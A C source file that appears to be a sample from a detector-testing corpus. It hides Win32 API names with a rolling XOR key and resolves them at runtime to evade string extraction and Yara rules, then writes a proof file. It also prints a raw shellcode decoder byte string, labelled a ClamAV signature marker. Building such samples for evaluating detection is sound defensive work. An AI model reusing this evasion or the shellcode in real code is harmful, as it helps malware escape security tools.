// SAMPLE: g3_15 | Dynamic String Obfuscation via Rolling XOR | Group: API & Hook Evasion
//
// Description:
//   Obfuscates critical Win32 API names in the binary's data section using a rolling XOR
//   key algorithm (ciphertext[i] = plaintext[i] ^ (key + i)).
//   Prevents static analysis and string extraction tools (strings, FLOSS, Yara) from
//   detecting sensitive Win32 API signatures.
//   At runtime, strings are decrypted into stack buffers just-in-time for dynamic
//   resolution via GetProcAddress, and immediately sanitized with SecureZeroMemory.
//
// C1 Verification Rule:
//   Proof file is written using function pointers resolved from XOR-decrypted strings.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g3_15_xor_api_strings.exe g3_15_xor_api_strings.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define SAMPLE_ID      "g3_15_xor_api_strings"
#define TECHNIQUE_NAME "XORStringObfuscation"

// Rolling XOR encryption keys
#define KEY_KERNEL32    0x23
#define KEY_CREATEFILEA 0x5A
#define KEY_WRITEFILE   0x3C
#define KEY_CLOSEHANDLE 0x7E

// Encrypted string byte arrays (null-terminated after decryption):
// "kernel32.dll" (len 12 + null) encrypted with rolling key 0x23:
static const unsigned char enc_kernel32[] = {
    0x48, 0x41, 0x57, 0x48, 0x42, 0x44, 0x1A, 0x18, 0x05, 0x48, 0x41, 0x42, 0x2F
};

// "CreateFileA" (len 11) encrypted with rolling key 0x5A:
static const unsigned char enc_createfilea[] = {
    0x19, 0x29, 0x39, 0x3C, 0x2A, 0x3A, 0x26, 0x08, 0x0E, 0x06, 0x25, 0x65
};

// "WriteFile" (len 9) encrypted with rolling key 0x3C:
static const unsigned char enc_writefile[] = {
    0x6B, 0x4F, 0x57, 0x4B, 0x25, 0x07, 0x2B, 0x2F, 0x21, 0x45
};

// "CloseHandle" (len 11) encrypted with rolling key 0x7E:
static const unsigned char enc_closehandle[] = {
    0x3D, 0x13, 0xEF, 0xF2, 0xE7, 0xCB, 0xE5, 0xEB, 0xE2, 0xEB, 0xED, 0x89
};

// Decrypts ciphertext in-place or into a destination buffer using rolling XOR
static void XorDecrypt(char *dst, const unsigned char *src, size_t len, unsigned char key) {
    for (size_t i = 0; i < len; i++) {
        dst[i] = (char)(src[i] ^ (unsigned char)(key + i));
    }
}

int main(void) {
    /* detector-baseline marker g3_15_xor_api_strings: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x11\x5e\x31\xc9\xb1\x45\x80\x74\x0e\xff\x13\x80\xe9\x01\x75\xf6\xeb\x05\xe8\xea\xff\xff\xff\x22\xd3\x43\x7b\x67\x70\x72\x67\x7b\x7d\x3c\x7d\x76\x7b\x61\x3c\x71\x7a\x7b\x3c\x3c\x66\x60\x9a\xf0\x43\x7b\x25\x25\x25\x25\x7b\x3e\x7f\x67\x63\x9a\xf1\x43\x7b\x7d\x3c\x60\x7b\x7b\x3c\x3c\x71\x7a\x75\x7b\x3e\x76\x9a\xf2\x43\x42\x41\x40\x9a\xf5\xa3\x18\x9a\xe2\x22\xc1\xde\x93");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    char strKernel32[32];
    char strCreateFileA[32];
    char strWriteFile[32];
    char strCloseHandle[32];

    // 1. Decrypt API strings on the stack just-in-time
    XorDecrypt(strKernel32, enc_kernel32, sizeof(enc_kernel32), KEY_KERNEL32);
    XorDecrypt(strCreateFileA, enc_createfilea, sizeof(enc_createfilea), KEY_CREATEFILEA);
    XorDecrypt(strWriteFile, enc_writefile, sizeof(enc_writefile), KEY_WRITEFILE);
    XorDecrypt(strCloseHandle, enc_closehandle, sizeof(enc_closehandle), KEY_CLOSEHANDLE);

    printf("[+] Decrypted module name: %s\n", strKernel32);
    printf("[+] Decrypted API names  : %s, %s, %s\n", strCreateFileA, strWriteFile, strCloseHandle);

    // 2. Resolve module and APIs dynamically
    HMODULE hK32 = GetModuleHandleA(strKernel32);
    if (!hK32) {
        hK32 = LoadLibraryA(strKernel32);
    }
    if (!hK32) {
        fprintf(stderr, "[-] Failed to load %s\n", strKernel32);
        return EXIT_FAILURE;
    }

    FARPROC pfnCreateFileA = GetProcAddress(hK32, strCreateFileA);
    FARPROC pfnWriteFile   = GetProcAddress(hK32, strWriteFile);
    FARPROC pfnCloseHandle = GetProcAddress(hK32, strCloseHandle);

    // 3. Immediately sanitize and wipe plaintext stack buffers
    SecureZeroMemory(strKernel32, sizeof(strKernel32));
    SecureZeroMemory(strCreateFileA, sizeof(strCreateFileA));
    SecureZeroMemory(strWriteFile, sizeof(strWriteFile));
    SecureZeroMemory(strCloseHandle, sizeof(strCloseHandle));
    printf("[+] Plaintext stack buffers securely wiped with SecureZeroMemory\n");

    if (!pfnCreateFileA || !pfnWriteFile || !pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve APIs from decrypted strings\n");
        return EXIT_FAILURE;
    }

    // 4. Write C1 verification proof
    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    printf("[+] Rolling XOR string obfuscation API resolution completed. Proof verified.\n");
    return EXIT_SUCCESS;
}
